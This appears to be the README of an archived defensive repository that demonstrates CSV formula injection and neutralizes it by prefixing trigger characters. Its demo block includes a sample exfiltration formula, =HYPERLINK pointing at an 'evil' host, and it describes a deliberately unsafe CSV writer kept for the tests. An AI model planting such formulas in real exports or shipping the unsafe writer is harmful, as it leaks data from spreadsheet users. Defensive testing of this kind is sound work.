> **Moved.** This guard is now `quill` in [appsec-gates](https://github.com/Unskilled0ne/appsec-gates), alongside the other application-security guards and an AST scanner. This repository is archived.

# quill

**User data exported to CSV without formula injection — proven both ways in CI.**

CSV / formula injection is the export-side bug people forget: a cell whose text
begins with `=`, `+`, `-`, `@` (or a leading tab/CR) is run as a **formula** when
the file is opened in Excel, Sheets or LibreOffice. So attacker-controlled data
exported to CSV — a name, a comment — can fire `=HYPERLINK(...)` to exfiltrate
other cells, or worse. `quill` shows the naive export **keeping a live formula**,
then shows the safe export neutralizing it — on every push.

```
write_csv_unsafe([... "=HYPERLINK(\"http://evil\"&A1)" ...])  ─► cell starts with "="   → FORMULA (the risk)
write_csv_safe(   same rows)                                   ─► cell starts with "'="   → INERT TEXT
write_csv_safe(   "+1-555-0100" / "@handle")                   ─► prefixed with "'"        → INERT TEXT
write_csv_safe(   "alice")                                      ─► unchanged                → OK
```

## How it works

[`quill.py`](quill.py):

- **`neutralize(cell)`** — if the cell's text starts with a formula trigger
  (`= + - @ \t \r`), it is prefixed with a single quote `'`, which spreadsheets
  treat as "this is literal text, not a formula". Other cells are untouched.
- **`write_csv_safe(rows, fh)`** — writes every cell through `neutralize` with the
  stdlib `csv` writer (which also handles quoting/escaping of delimiters).
- **`write_csv_unsafe`** — writes cells verbatim, included only to demonstrate
  the injection in the tests.

## Run it

Requires Docker.

```bash
bash tests/run_csvinject.sh
```

Expected tail:

```
 quill csv injection: 7 passed, 0 failed
```

## Layout

```
quill.py            neutralize + write_csv_safe (neutralized) + write_csv_unsafe (the demo)
tests/test_quill.py the two-way proof (formula kept raw, then neutralized; benign unchanged; parses back)
tests/run_csvinject.sh runs it in a pinned Python image
.github/workflows/  CI: the CSV-injection proof + shellcheck
```

## Limits (what this does and does not prove)

- **CSV escaping ≠ formula neutralization.** The stdlib `csv` module quotes
  delimiters and newlines correctly, but it will happily write a cell that starts
  with `=` — quoting is about parsing the CSV, neutralization is about how a
  spreadsheet *evaluates* a cell. You need both; `quill` adds the second.
- **The prefix is one accepted mitigation.** Prefixing with `'` (or a leading
  space, or wrapping in quotes depending on consumer) is the common fix; some
  teams instead reject such values at input. Pick one and apply it to every
  exported, user-influenced field.
- **The real fix is often a real format.** If recipients open these in Excel,
  consider exporting `.xlsx` with text-typed cells (which don't evaluate) rather
  than CSV. quill covers the CSV case you can't avoid.
- **`write_csv_unsafe` is a teaching device** that must never ship for untrusted
  data.

## License

MIT — see [LICENSE](LICENSE).
